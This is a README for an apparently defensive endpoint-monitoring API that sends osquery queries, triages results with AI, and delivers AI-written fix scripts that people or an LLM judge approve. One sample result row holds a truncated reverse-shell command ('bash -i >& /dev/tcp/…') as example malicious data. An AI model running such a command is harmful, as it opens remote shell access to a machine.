# Boombox API

The one Python (FastAPI) API for both the clients and the dashboard. It hands out osquery
queries, checks the results with Jev, has OpenAI write a fix script for anything bad, and
saves it in the database. A person reviews it on the dashboard, and the client picks up
approved scripts by polling for them.

Run it with the rest of the stack: `docker compose up --build` from the repo root, then open
http://localhost:8080/docs.

To try the endpoints in [Bruno](https://www.usebruno.com/), open the collection in
`bruno/` (Bruno: Open Collection, pick that folder). It has one request per endpoint with
example bodies. Run **1 Client → Register** first: it saves the client_id for the rest.

## Files

| File | What it does |
|---|---|
| `main.py` | Puts the app together, plus `GET /health`. Start reading here. |
| `auth.py` | Works out which client is calling, from the `X-Client-Id` header. |
| `schemas.py` | The JSON shapes going in and out. |
| `ingest/routes.py` | Register, poll for queries, and send results. |
| `ingest/queries.py` | The catalog of ready-made osquery queries for each OS. New clients get the standard ones. |
| `triage/scope.py` | Rows never sent to Jev: the client's own requests, closed connections, Tailscale. |
| `triage/decision.py` | Asks Jev whether each row is benign, suspicious or malicious. |
| `analysis/remediation.py` | Asks OpenAI to write a fix script. |
| `analysis/judge.py` | The LLM judge: a second OpenAI call grades each fix (approve / needs review, risk, reason). |
| `ai.py` | Sends a prompt to the AI and gets structured output back: OpenAI by default, or GitHub Copilot (`AI_PROVIDER=copilot`). |
| `usage.py` | Simple AI cost tracking: one row per AI call in `~/.boombox/ai-costs.db` (SQLite), with prices per model. |
| `remediation/save.py` | Saves fix scripts, asks the judge, auto-approves if that's on, and hands out approved ones. |
| `remediation/discord.py` | Posts a formatted Discord embed for each newly saved alert when `DISCORD_WEBHOOK_URL` is configured; severity controls its color and icon. |
| `remediation/routes.py` | Deliver approved fix scripts and accept their execution results. |
| `dashboard/routes.py` | The dashboard's endpoints: clients (disable/enable), fix script review, each client's queries. |
| `analysis/checks.py` | Checks each fix script before saving it: bash (bash -n, ShellCheck, read-only variables) and PowerShell (built-in variables, common mistakes). |
| `storage/database.py` | All the SQL (Aidan). |
| `bruno/` | A Bruno collection with an example request for every endpoint. |

## For the clients (Kade, Mateo)

### 1. Register once

```bash
curl -X POST localhost:8080/api/v1/clients -H "Content-Type: application/json" \
  -d '{"hostname": "ubuntu-01", "os": "linux", "os_version": "Ubuntu 24.04.1 LTS"}'
```

```json
{"client_id": "a7c55be4-b85b-4c7c-9666-82e863e4ea7f"}
```

All three fields are required:

- `hostname`: the machine's name
- `os`: `linux` or `windows`
- `os_version`: the OS's "pretty name", e.g. `Ubuntu 24.04.1 LTS` or `Windows 11 Pro`

Save the `client_id` it returns and send it on every other request:

```
X-Client-Id: a7c55be4-b85b-4c7c-9666-82e863e4ea7f
```

An unknown id gets a 401.

### 2. Then repeat forever

There are two things to poll. They can run in the same loop or in separate ones. Our
clients poll every 10 seconds by default (set in each client's `.env`). Every results
upload is a Jev call, so polling less often costs less: each row costs about $0.0000123 per
poll (see **AI cost** below). Both need the `X-Client-Id` header.

| Endpoint | Gives you | Then |
|---|---|---|
| `GET /api/v1/poll/queries` | osquery queries to run | run each one and `POST /api/v1/results` with the rows |
| `GET /api/v1/poll/remediations` | approved fix scripts | run each one and `POST /api/v1/remediations/{remediation_id}/result` with its execution result |

### Queries

**`GET /api/v1/poll/queries`** returns:

```json
[
  {"name": "processes", "sql": "SELECT pid, parent, name, path, cmdline, uid, on_disk FROM processes"},
  {"name": "cron_jobs", "sql": "SELECT command, path FROM crontab"}
]
```

Run each one with osquery, e.g. `osqueryi --json "<sql>"`, and send all the rows back.

Each client has its own list of queries. A new client starts with the standard ones for its
OS (from `ingest/queries.py`); people then turn them on or off, edit them, or add more on the
dashboard's Clients page. Only the ones turned on are handed out.

**Results body** (`POST /api/v1/results`):

```json
{
  "results": [
    {"name": "processes", "rows": [{"pid": "4242", "name": "bash", "cmdline": "bash -i >& /dev/tcp/…"}]},
    {"name": "cron_jobs", "rows": []},
    {"name": "admin_users", "error": "no such table"}
  ]
}
```

- `name` is the query's name from `/poll/queries`.
- `rows` is exactly what `osqueryi --json` printed. Don't convert anything.
- If a query failed, send `error` instead of `rows`.

The answer is the server's decision. If anything looked bad, a fix script is written in the
background (OpenAI can take a minute or two), graded by the LLM judge, and waits for a
person to approve it (or is approved right away if auto-approve is on and the judge
approves it).

```json
{"verdict": "malicious", "findings": [{"query": "processes", "row": {"pid": "4242"}, "verdict": "malicious", "confidence": 0.98}]}
```

### Remediations

**`GET /api/v1/poll/remediations`** returns the approved fix scripts assigned to the client:

```json
[
  {"id": 2, "script": "#!/usr/bin/env bash\necho 'hello'\n"}
]
```

Linux clients get bash scripts and Windows clients get PowerShell. Scripts are multi-line,
so save each one to a file and run the file:

- Linux: `bash /tmp/boombox-<id>.sh`
- Windows: `powershell -ExecutionPolicy Bypass -File C:\Windows\Temp\boombox-<id>.ps1`

**Each nonempty approved script is offered once.** Polling sets `execution_status` to `delivered` and records
`delivered_at` as the server hands out the script. If the client crashes before running it
or reporting the result, the script remains `delivered`. An approved remediation with a
missing or empty stored script is delivered with `"script": ""`.

After the script exits, send `POST /api/v1/remediations/{remediation_id}/result` with the
`X-Client-Id` header and the remediation `id` from the poll in the URL. Send a JSON body
with `status` (`succeeded` or `failed`), `exit_code` (a signed 32-bit integer), and strings
`stdout` and `stderr`. Use an empty string for an empty stream. The server preserves
newlines and NUL characters in the output.

The endpoint returns HTTP 200 with the stored result:

```json
{
  "id": 2,
  "execution_status": "succeeded",
  "exit_code": 0,
  "stdout": "hello\n",
  "stderr": "",
  "reported_at": "2026-12-29T15:30:00Z"
}
```

An identical retry returns the same result and `reported_at`. An undelivered script or a
different result after the first report gets HTTP 409. A missing script or a script assigned
to another client gets HTTP 404.

### Shell client demo

Use Bash, curl, and jq with an existing registered test client. Approve a remediation for
that client before running the demo. Use a dedicated test client with only the target
remediation awaiting delivery and no endpoint polling with the same client ID. The poll
marks every approved, undelivered remediation for the client as delivered.

From the repository root, set `BASE_URL` to the API origin and replace the example
`CLIENT_ID` and `REMEDIATION_ID` with your test client's ID and its approved remediation ID.

```bash
BASE_URL=http://localhost:8080 \
CLIENT_ID=00000000-0000-0000-0000-000000000000 \
REMEDIATION_ID=2 \
bash server/api/demo/remediation-result-feedback.sh
```

The demo polls for the remediation, records a simulated success with exit code 0 and
sample output, and prints the remediation ID, execution status, exit code, stdout, stderr,
and report time as JSON. Use a fresh approved remediation for each run.

### Trying it by hand

The database starts empty, so register a client first. The easiest way is the browser page
at http://localhost:8080/docs, where every endpoint has a "Try it out" button. With `curl`:

```bash
# 1. Register and save the client_id
curl -s -X POST localhost:8080/api/v1/clients -H 'Content-Type: application/json' \
  -d '{"hostname": "test-box", "os": "linux", "os_version": "Ubuntu 24.04 LTS"}'

# 2. Poll for queries
curl -s localhost:8080/api/v1/poll/queries -H "X-Client-Id: <client_id>"

# 3. Send results (see the format above). Bad rows get a fix script about a minute later.
curl -s -X POST localhost:8080/api/v1/results -H "X-Client-Id: <client_id>" \
  -H 'Content-Type: application/json' -d @results.json

# 4. Approve the fix on the dashboard (http://localhost), then poll to deliver it
curl -s localhost:8080/api/v1/poll/remediations -H "X-Client-Id: <client_id>"

# 5. Run the script and report what it returned. Replace 2 with the ID from the poll.
curl -s -X POST localhost:8080/api/v1/remediations/2/result \
  -H "X-Client-Id: <client_id>" -H 'Content-Type: application/json' \
  -d '{"status":"succeeded","exit_code":0,"stdout":"hello\n","stderr":""}'

# 6. Read the stored execution result on the dashboard API using the same ID
curl -s localhost:8080/api/v1/remediations/2
```

### Query report history

The server saves the original JSON body of each valid, authenticated
`POST /api/v1/results` in PostgreSQL before running triage. Each row in
`query_reports` has the client ID, server receive time, full payload (including
query errors), and triage status. The payload is stored as bytes so the original
JSON is available for future views and investigations.

The API still returns the triage decision on success and HTTP 503 if the AI
keys are missing. A saved report can have triage status `pending` (analysis
hasn't finished), `unavailable` (AI keys are missing), `failed` (triage raised
an error), or `completed` (triage returned a decision). Status tracks triage
only. Each submission gets its own row, including retries. Results identify
queries by name, so the report cannot reliably identify the SQL revision run
if a query was edited while the client was working.

For an environment default, set `DISCORD_WEBHOOK_URL` in the repo root `.env` file. If
the stack is already running, use `docker compose up -d api` from the repo root to apply
the new configuration. The API posts a notification after saving each newly generated
remediation. Alert processing continues if the webhook is unavailable.

In **Platform Settings**, the **Discord Notifications** switch controls sending for all
devices. It defaults to on and is saved in PostgreSQL, so switching it off survives dashboard
refreshes and API restarts. With no webhook configured, the switch displays **Not Configured**
and is disabled.
Settings that cannot be read or saved show an error instead of assuming notifications are on.

### Shared Platform Settings

Platform Settings can replace the Discord webhook, OpenAI and TypeSafe API keys, and
the GitHub Copilot token. It also selects the models, providers, and reasoning effort
on this deployment. A save takes effect on subsequent requests and alerts without
restarting the API. The database stores overrides, and the existing environment
values are defaults for any field that has never been saved.

To enable editing, provision two different values in the API environment:

- `BOOMBOX_SETTINGS_ADMIN_KEY` is a random key of at least 32 characters. Operators
  enter it to save settings. The browser does not persist it after saving.
- `BOOMBOX_SETTINGS_ENCRYPTION_KEY` is a Fernet key. Store and back it up separately
  from the database. The API uses it to encrypt webhook URLs and provider credentials
  before saving them. Replacing this key without migrating the stored values makes
  those values unreadable.

Restart or recreate the API once to read the two bootstrap values. Use an HTTPS
dashboard URL for shared use. The editor can also be used from a local loopback URL
for development. Configure the database connection, server addresses, and the two
bootstrap keys in the deployment environment.

`GET /api/v1/platform-settings` returns model settings, credential availability, and
whether editing is enabled. `PATCH /api/v1/platform-settings` accepts supplied fields
from the editor and requires the `X-Settings-Key` header. Neither endpoint returns
credential values. The browser may leave any credential field blank to keep its
current value.

### Query history and change detection

The dashboard reads report summaries and detected changes through
`GET /api/v1/clients/{client_id}/query-history`. Use `before` with the returned
`next_before` to page through older reports. Fetch the full contents of one report
with `GET /api/v1/clients/{client_id}/query-reports/{report_id}`. These are dashboard
operator routes and should stay on the trusted dashboard network.

For a query with change tracking enabled, the server compares successful reports
for the same device and issued query revision. Row order does not affect the
comparison. Custom queries track changes by default. Configure `comparison_keys`
in Client Settings to pair rows by unique values when viewing the before and after
reports. AI triage runs independently of change detection.

## For the dashboard

The website calls these through nginx (`http://localhost/api/...`). Every endpoint, with
examples, is on http://localhost:8080/docs under **dashboard**.

| Method | Path | Body | Notes |
|---|---|---|---|
| GET | `/health` | | `{"status": "ok", "database": "ok"}`, or 503 if the database is down |
| GET / PUT | `/api/v1/settings` | `{auto_approve?, discord_notifications_enabled?}` | PUT saves only supplied settings. GET also returns the read-only `discord_webhook_configured` flag; the webhook URL stays private. |
| GET | `/api/v1/usage?days=7` | | AI calls and estimated cost, by step and model |
| GET | `/api/v1/endpoints` | | Every client: type (`os_type`), version, `status`, event counts, pending fixes by severity |
| POST | `/api/v1/clients/{client_id}/disable` | | It gets a 403 on every request until enabled again; history stays |
| POST | `/api/v1/clients/{client_id}/enable` | | |
| GET | `/api/v1/remediations` | | Every fix script, newest first |
| GET | `/api/v1/remediations/{id}` | | One fix script (the dashboard re-reads a fix when it's opened) |
| POST | `/api/v1/remediations` | `{client_id, title, severity, proposed_script, summary?, created_by?}` | A fix written by hand on the Clients page; saves a `manual` event for it |
| PUT | `/api/v1/remediations/{id}/script` | `{proposed_script}` | Only while `pending_review` (409 after) |
| POST | `/api/v1/remediations/{id}/approve` | `{reviewed_by}` | Requires a nonempty script awaiting review (409 otherwise) |
| POST | `/api/v1/remediations/{id}/deny` | `{reviewed_by}` | Only while `pending_review` (409 after) |
| GET | `/api/v1/default-queries?os=linux` | | The catalog of ready-made queries for `linux` or `windows` |
| GET | `/api/v1/clients/{client_id}/queries` | | Every query the client has; `?enabled_only=true` for just the ones turned on |
| POST | `/api/v1/client-queries` | `{client_id, query_name, query_configuration: {query, source}, enabled?}` | `source` is `default` or `custom`; names are unique per client (409) |
| PUT | `/api/v1/client-queries/{id}` | `{query_configuration, enabled, query_name?}` | Its `version` goes up by 1; `query_name` renames it (409 if taken) |
| DELETE | `/api/v1/client-queries/{id}` | | Takes the query away from the client |

A fix's review `status` goes from `pending_review` to `approved` or `denied`.
The remediation list and detail responses include `execution_status`, `delivered_at`,
`reported_at`, `exit_code`, `stdout`, and `stderr`. These fields start as `null`.
Polling sets `execution_status` to `delivered` and fills in `delivered_at`. Reporting
the result sets `execution_status` to `succeeded` or `failed` and fills in the report
time, exit code, and output. The review status stays `approved` through delivery and
reporting.

Legacy records with `status: "executed"` may still have `execution_status: null` because
earlier versions did not collect client results. Use the `executed` status to distinguish
those records from an approved script awaiting delivery.

The remediation list and detail endpoints require no caller authentication. Anyone who
can reach port 8080 can read full stdout and stderr for all clients.

Errors look like `{"detail": "..."}`. A request in the wrong format gets FastAPI's usual
422 with a list of what's wrong.

## LLM judge and auto-approve

Every fix OpenAI writes is graded by a second OpenAI call (`analysis/judge.py`, model
`JUDGE_MODEL`, default the same as `OPENAI_MODEL`). It answers with structured output:
`approve` or `needs_review`, a risk level and a reason, all shown on the dashboard. It only
approves a script that touches just what the findings point at, quarantines instead of
deleting, and does nothing broad or risky; when in doubt it says `needs_review`.

Auto-approve is off by default. Turn it on with the switch on the Review page (or
`PUT /api/v1/settings`). Then a new fix that the judge approves **and** that passed the
automatic checks is approved right away (`reviewed_by` = `llm-judge`) and runs on the
client's next poll. Everything else still waits for a person. Hand-written fixes are never
judged or auto-approved.

## AI cost

Every AI call adds a row to a small SQLite file, `~/.boombox/ai-costs.db` on the computer
running Boombox (Compose mounts `~/.boombox` into the API). It's kept outside the main
database, so resetting Boombox (`demo/start.sh`, `docker compose down -v`) never deletes it,
and every Boombox stack on that computer adds to the same file. Each row has the step (`triage`, `fix` or `judge`), model,
tokens and an estimated cost from `PRICES` in `usage.py`. The dashboard's Dashboard page
shows the totals ("AI cost"), and so does `GET /api/v1/usage?days=7`, along with two averages:
the cost **per fix** (OpenAI writing it + the judge) and **triage per client per hour** it's
running (Jev). Update `PRICES` when
you change models or prices change.

What we measured (December 1, with one client sending only the `processes` query):
- **Triage grows with rows × polls.** Each row is its own Jev question with the full
  instructions, about 293 input tokens, so about **$0.0000123 per row per poll**. Every poll
  re-checks every row, even if nothing changed.
- 5 processes (the demo container) every 10 s: about $0.025 an hour. 200 processes (a
  typical server) every 10 s: about **$0.89 an hour** (about $637 a month); every 300 s
  (the Windows default): about $0.03 an hour.
- **A fix plus its judge costs about 1.8¢ per attack** (measured on 9–15 row snapshots).
- Cheaper triage (not built yet): send only rows that are new or changed since the last
  poll, or send the instructions once per request instead of once per row.

## Running on GitHub Copilot instead of OpenAI

Boombox can use your GitHub Copilot plan (for example the free Student plan) instead of
paying OpenAI and TypeSafe. It talks to Copilot through the official
[Copilot SDK](https://github.com/github/copilot-sdk) (`microsoft-copilot-sdk` on PyPI),
in `ai.py`. OpenAI stays the default; nothing changes unless you set these in `.env`:

| Variable | Set it to | What it does |
|---|---|---|
| `AI_PROVIDER` | `copilot` | The fix writer and the judge use Copilot (default `openai`). |
| `TRIAGE_PROVIDER` | `copilot` | Triage uses Copilot instead of Jev (default `jev`). Read the limits below first. |
| `COPILOT_MODEL` | `auto` | Student and Free plans can only use `auto` (Copilot picks the model). Paid plans can name one. |
| `COPILOT_GITHUB_TOKEN` | a token | Which GitHub account (and Copilot plan) pays. |

Then `docker compose up --build`. Keys you no longer use (`OPENAI_API_KEY`,
`TYPESAFE_API_KEY`) can stay blank.

**Making the token:** GitHub, Settings → Developer settings → Personal access tokens →
Fine-grained tokens → Generate new token. Resource owner: your own account. Under
Permissions, Account tab, add **Copilot Requests**. Nothing else is needed. Paste the
`github_pat_...` token into `COPILOT_GITHUB_TOKEN` in `.env` (never commit it). For quick
local tests, `gh auth token` also works. Classic `ghp_` tokens do **not** work. When
the API runs outside Docker under a user already signed in to `gh`, leave the token
blank in both Platform Settings and the environment to use that login. A CLI login
on your laptop is separate from the credentials available to a remote API or container.

**How it works:** every call starts a small Copilot runtime process (downloaded into the
image by the Dockerfile; no Node.js or Copilot CLI needed) with all of Copilot's agent tools
turned off (no shell, files or web), our instructions as the whole system prompt, and a JSON
schema for the answer. The data comes from possibly hacked machines, so Copilot only ever
gets text in and gives JSON out.

**Limits (December 2026, check
[GitHub's billing docs](https://docs.github.com/en/copilot/concepts/billing/usage-based-billing-for-individuals)):**
- Copilot is billed in **AI credits** (1 credit = $0.01) by tokens. The Student plan gets
  **200 credits a month** (about $2 worth), reset on the 1st; when they run out, calls fail
  until the reset (or you add a budget). Check what's left on github.com → Settings → Copilot.
- The AI cost page shows Copilot calls as `copilot/<model>` with the cost the SDK reports,
  so you can see how fast credits go. What we measured with `auto`: a fix about 0.12 credits,
  a judge about 0.04, triage about 0.01 for 3 rows.
- **Triage on Copilot burns credits fast**: it runs on every poll. A machine with 200
  processes polling every 10 s would use the Student plan's month of credits in hours. Use
  it only for demos with few rows or slow polling; Jev (or OpenAI-compatible APIs later) is
  the long-term option.
- Each call starts the runtime first, so it adds a few seconds (we saw 6–20 s per call).
- Triage on Copilot is slow: rows go 100 at a time and each request takes 6–20 s, so a
  big snapshot can take longer than the client waits for an answer (120–180 s). If Copilot
  leaves a row out, the poll fails (like Jev) rather than calling that row benign.
- GitHub also has rate limits for Copilot that it doesn't publish; heavy use can get
  temporarily refused.

To check it works: from this folder, `uv run python ai.py` (asks Copilot what 2+2 is).

## Good to know

- **The client_id is the only "login".** This is a proof of concept. The dashboard
  endpoints don't check who is calling at all, so keep port 8080 off the public internet
  until operator authentication is added.
- **One fix per attack.** Clients send the same results on every poll, and one attack shows
  up as several rows (a process, its children, its connection). Processes are grouped by
  family (following parent processes up), so while an attack has a fix waiting for review
  or approved, it doesn't get another one. A different attack gets its own fix right away.
  Once a fix is denied or sent to the client, anything still there gets a new fix.
  (`remediation/save.py`)
- **Fix scripts run as whatever user the client runs as.** Only approved scripts are handed out.
- **To change the AI:** `triage/decision.py` and `analysis/remediation.py` each have one
  function (`decide` and `make_script`). Change what's inside; keep the inputs and outputs.
  To switch between OpenAI and GitHub Copilot, just set `AI_PROVIDER` (see above).
- **To add a package:** run `uv add <package>` here, then commit `pyproject.toml` and `uv.lock`.
- **Running without Docker:** start the database (`docker compose up database`), then from
  this folder with the variables from `.env` exported: `uv run uvicorn main:app --reload --port 8080`.
